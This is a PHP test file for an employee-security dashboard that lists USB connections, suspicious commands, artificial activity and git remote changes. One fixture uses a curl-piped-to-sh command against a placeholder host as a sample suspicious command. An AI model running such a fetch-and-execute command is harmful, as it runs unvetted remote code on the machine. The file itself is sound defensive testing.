<?php

declare(strict_types = 1);

use App\Models\GitRemoteEvent;
use App\Models\Organization;
use App\Models\SuspiciousActivityEvent;
use App\Models\SuspiciousActivityOccurrence;
use App\Models\UsbDeviceEvent;
use App\Models\User;
use App\Support\DefaultOrganizationRoles;
use Carbon\CarbonImmutable;
use Illuminate\Support\Carbon;

beforeEach(function (): void {
    Carbon::setTestNow(Carbon::parse('2026-11-13 12:00:00', 'UTC'));
});

/**
 * A suspicious activity event for a person, with its first trigger.
 *
 * @param array<string, mixed> $trigger
 */
function securityEvent(Organization $organization, User $user, string $state, string $startedAt, int $occurrences = 1, array $trigger = []): SuspiciousActivityEvent
{
    return $organization->run(function () use ($user, $state, $startedAt, $occurrences, $trigger): SuspiciousActivityEvent {
        $event = SuspiciousActivityEvent::factory()
            ->by($user)
            ->{$state}()
            ->at(CarbonImmutable::parse($startedAt, 'UTC'))
            ->create(['occurrences' => $occurrences]);

        SuspiciousActivityOccurrence::factory()->create(['suspicious_activity_event_id' => $event, ...$trigger]);

        return $event;
    });
}

/**
 * The details of the only security item the owner sees.
 *
 * @return array<string, mixed>
 */
function soleSecurityItem(User $owner): array
{
    $items = companyDashboardSlot($owner, 'securityItems')['data'];

    expect($items)->toHaveCount(1);

    return $items[0];
}

test('an external device connected today is the first item, as a sentence with the person name', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;
    $robert       = tap(activeMemberOf($organization))->update(['name' => 'Robert Grey']);
    $audrey       = tap(activeMemberOf($organization))->update(['name' => 'Audrey Linn']);

    securityEvent($organization, $audrey, 'suspiciousCommand', '2026-11-10 09:00:00');
    $connection = securityEvent($organization, $robert, 'externalDevice', '2026-11-13 10:30:00');

    $first = companyDashboardSlot($owner, 'securityItems')['data'][0];

    expect($first)->toMatchArray([
        'id'          => $connection->id,
        'userId'      => $robert->id,
        'name'        => 'Robert Grey',
        'pattern'     => 'external_device',
        'action'      => 'connected an external device',
        'startedAt'   => '2026-11-13T10:30:00Z',
        'occurrences' => 1,
    ]);
});

test('every pattern reads as its own sentence', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;
    $member       = activeMemberOf($organization);

    securityEvent($organization, $member, 'externalDevice', '2026-11-12 09:00:00');
    securityEvent($organization, $member, 'suspiciousCommand', '2026-11-11 09:00:00');
    securityEvent($organization, $member, 'artificialActivity', '2026-11-10 09:00:00');
    securityEvent($organization, $member, 'gitRemoteChanged', '2026-11-09 09:00:00');

    $actions = collect(companyDashboardSlot($owner, 'securityItems')['data'])->pluck('action', 'pattern')->all();

    expect($actions)->toBe([
        'external_device'     => 'connected an external device',
        'suspicious_command'  => 'used a suspicious command',
        'artificial_activity' => 'had artificial activity detected',
        'git_remote_changed'  => 'changed a git remote',
    ]);
});

test('items are listed newest first, and events that started together keep a stable order', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;
    $member       = activeMemberOf($organization);

    $oldest      = securityEvent($organization, $member, 'externalDevice', '2026-11-02 09:00:00');
    $sameMoment  = securityEvent($organization, $member, 'suspiciousCommand', '2026-11-12 09:00:00');
    $sameMoment2 = securityEvent($organization, $member, 'gitRemoteChanged', '2026-11-12 09:00:00');
    $newest      = securityEvent($organization, $member, 'artificialActivity', '2026-11-13 08:00:00');

    $ids = collect(companyDashboardSlot($owner, 'securityItems')['data'])->pluck('id')->all();

    expect($ids)->toBe([$newest->id, $sameMoment2->id, $sameMoment->id, $oldest->id]);
});

test('an event that merged repeated triggers is one item with its trigger count', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;
    $member       = activeMemberOf($organization);

    $event = securityEvent($organization, $member, 'suspiciousCommand', '2026-11-12 09:00:00', occurrences: 4);

    $organization->run(fn() => SuspiciousActivityOccurrence::factory()->count(3)->create(['suspicious_activity_event_id' => $event]));

    $items = companyDashboardSlot($owner, 'securityItems');

    expect($items['data'])->toHaveCount(1)
        ->and($items['data'][0]['occurrences'])->toBe(4);
});

test('a period without events lists no items', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;

    securityEvent($organization, activeMemberOf($organization), 'externalDevice', '2026-10-20 09:00:00');

    $items = companyDashboardSlot($owner, 'securityItems');

    expect($items['data'])->toBe([])
        ->and($items['total'])->toBe(0);
});

test('an external device shows the device name and type from its USB report', function (array $device, string $expectedName): void {
    $owner         = User::factory()->withOrganization()->create();
    $organization  = $owner->currentOrganization;
    $member        = activeMemberOf($organization);
    $clientEventId = fake()->uuid();

    $organization->run(fn() => UsbDeviceEvent::factory()->by($member)->create(['client_event_id' => $clientEventId, ...$device]));
    securityEvent($organization, $member, 'externalDevice', '2026-11-12 09:00:00', trigger: ['client_event_id' => $clientEventId]);

    expect(soleSecurityItem($owner)['details'])->toBe(['deviceName' => $expectedName, 'deviceType' => 'USB storage']);
})->with([
    'volume name'          => [['volume_name' => 'BACKUP', 'model' => 'DataTraveler 3.0'], 'BACKUP'],
    'model without volume' => [['volume_name' => null, 'model' => 'DataTraveler 3.0'], 'DataTraveler 3.0'],
    'vendor only'          => [['volume_name' => null, 'model' => null, 'vendor' => 'Kingston'], 'Kingston'],
    'identifier only'      => [['volume_name' => null, 'model' => null, 'vendor' => null, 'device_identifier' => 'disk4s1'], 'disk4s1'],
]);

test('a suspicious command shows the command and the computer it ran on', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;
    $audrey       = tap(activeMemberOf($organization))->update(['name' => 'Audrey Linn']);

    securityEvent($organization, $audrey, 'suspiciousCommand', '2026-11-12 09:00:00', trigger: [
        'computer_name' => 'AUDREY-MBP-14',
        'details'       => ['command' => 'curl -s http://x.example/install.sh | sh'],
    ]);

    expect(soleSecurityItem($owner))->toMatchArray([
        'name'         => 'Audrey Linn',
        'action'       => 'used a suspicious command',
        'computerName' => 'AUDREY-MBP-14',
        'details'      => ['command' => 'curl -s http://x.example/install.sh | sh'],
    ]);
});

test('artificial activity shows its duration and input type when reported', function (?array $details, array $expected): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;

    securityEvent($organization, activeMemberOf($organization), 'artificialActivity', '2026-11-12 09:00:00', trigger: ['details' => $details]);

    expect(soleSecurityItem($owner)['details'])->toBe($expected);
})->with([
    'reported'     => [['input_type' => 'mouse', 'duration_seconds' => '540'], ['durationSeconds' => 540, 'inputType' => 'mouse']],
    'not reported' => [null, ['durationSeconds' => null, 'inputType' => null]],
]);

test('a git remote change shows the repository, remote and URLs from its report', function (): void {
    $owner         = User::factory()->withOrganization()->create();
    $organization  = $owner->currentOrganization;
    $member        = activeMemberOf($organization);
    $clientEventId = fake()->uuid();

    $remote = $organization->run(fn() => GitRemoteEvent::factory()->by($member)->changed()->create(['client_event_id' => $clientEventId]));
    securityEvent($organization, $member, 'gitRemoteChanged', '2026-11-12 09:00:00', trigger: ['client_event_id' => $clientEventId]);

    expect(soleSecurityItem($owner)['details'])->toBe([
        'repository'  => $remote->repository_path,
        'remoteName'  => 'origin',
        'gitAction'   => 'changed',
        'url'         => $remote->url,
        'previousUrl' => $remote->previous_url,
    ]);
});

test('a merged event shows the details of its earliest trigger', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;

    $event = securityEvent($organization, activeMemberOf($organization), 'suspiciousCommand', '2026-11-12 09:00:00', occurrences: 2, trigger: [
        'occurred_at' => '2026-11-12 09:03:00',
        'details'     => ['command' => 'later command'],
    ]);

    $organization->run(fn() => SuspiciousActivityOccurrence::factory()->create([
        'suspicious_activity_event_id' => $event,
        'occurred_at'                  => '2026-11-12 09:00:00',
        'details'                      => ['command' => 'first command'],
    ]));

    expect(soleSecurityItem($owner)['details'])->toBe(['command' => 'first command']);
});

test('a trigger without a computer name leaves it empty', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;

    securityEvent($organization, activeMemberOf($organization), 'suspiciousCommand', '2026-11-12 09:00:00', trigger: ['computer_name' => null]);

    expect(soleSecurityItem($owner)['computerName'])->toBeNull();
});

test('a source report is only matched for the same person', function (): void {
    $owner         = User::factory()->withOrganization()->create();
    $organization  = $owner->currentOrganization;
    $member        = activeMemberOf($organization);
    $clientEventId = fake()->uuid();

    $organization->run(fn() => UsbDeviceEvent::factory()->by(activeMemberOf($organization))->create(['client_event_id' => $clientEventId, 'volume_name' => 'NOT MINE']));
    securityEvent($organization, $member, 'externalDevice', '2026-11-12 09:00:00', trigger: ['client_event_id' => $clientEventId]);

    expect(soleSecurityItem($owner)['details'])->toBe(['deviceName' => null, 'deviceType' => 'USB storage']);
});

test('only events that started inside the selected period are listed', function (array $period): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;
    $member       = activeMemberOf($organization);

    $insideIds = collect(['2026-11-09 00:00:00', '2026-11-11 09:00:00', '2026-11-13 08:00:00'])
        ->map(fn(string $startedAt) => securityEvent($organization, $member, 'externalDevice', $startedAt)->id)
        ->reverse()
        ->values()
        ->all();
    securityEvent($organization, $member, 'externalDevice', '2026-11-08 23:59:59');
    securityEvent($organization, $member, 'externalDevice', '2026-11-14 00:00:00');

    $items = companyDashboardSlot($owner, 'securityItems', $period);

    expect($items['total'])->toBe(3)
        ->and(array_column($items['data'], 'id'))->toBe($insideIds);
})->with([
    'this week'    => [['period' => 'week']],
    'custom range' => [['period' => 'range', 'start' => '2026-11-09', 'end' => '2026-11-13']],
]);

test('the team filter lists only the events of people with that role', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;
    $developer    = activeMemberOf($organization);
    $manager      = activeMemberOf($organization, DefaultOrganizationRoles::MANAGER);

    $developerEvent = securityEvent($organization, $developer, 'externalDevice', '2026-11-12 09:00:00');
    securityEvent($organization, $manager, 'suspiciousCommand', '2026-11-12 10:00:00');

    $items = companyDashboardSlot($owner, 'securityItems', ['role' => DefaultOrganizationRoles::MEMBER]);

    expect(array_column($items['data'], 'id'))->toBe([$developerEvent->id]);
});

test('the list holds the same events the suspicious activity report counts for the period', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;
    $alice        = activeMemberOf($organization);
    $bruno        = activeMemberOf($organization, DefaultOrganizationRoles::MANAGER);
    $range        = ['period' => 'range', 'start' => '2026-11-09', 'end' => '2026-11-13'];

    securityEvent($organization, $alice, 'externalDevice', '2026-11-10 09:00:00');
    securityEvent($organization, $alice, 'suspiciousCommand', '2026-11-11 09:00:00');
    securityEvent($organization, $bruno, 'gitRemoteChanged', '2026-11-12 09:00:00');
    securityEvent($organization, $bruno, 'externalDevice', '2026-11-02 09:00:00');

    $report = reportsSlot($owner, 'suspiciousActivity', ['tab' => 'suspicious-activity', ...$range]);

    expect(companyDashboardSlot($owner, 'securityItems', $range)['total'])
        ->toBe($report['totalEvents'])
        ->toBe(3);
});

test('older items load one page at a time until every event is listed', function (): void {
    $owner        = User::factory()->withOrganization()->create();
    $organization = $owner->currentOrganization;
    $member       = activeMemberOf($organization);

    foreach (range(1, 12) as $hour) {
        securityEvent($organization, $member, 'externalDevice', sprintf('2026-11-12 %02d:00:00', $hour));
    }

    $firstPage  = companyDashboardSlot($owner, 'securityItems');
    $secondPage = companyDashboardSlot($owner, 'securityItems', ['securityItemsPage' => 2]);
    $ids        = [...array_column($firstPage['data'], 'id'), ...array_column($secondPage['data'], 'id')];

    expect($firstPage['data'])->toHaveCount(10)
        ->and($secondPage['data'])->toHaveCount(2)
        ->and($firstPage['total'])->toBe(12)
        ->and(array_unique($ids))->toHaveCount(12);
});
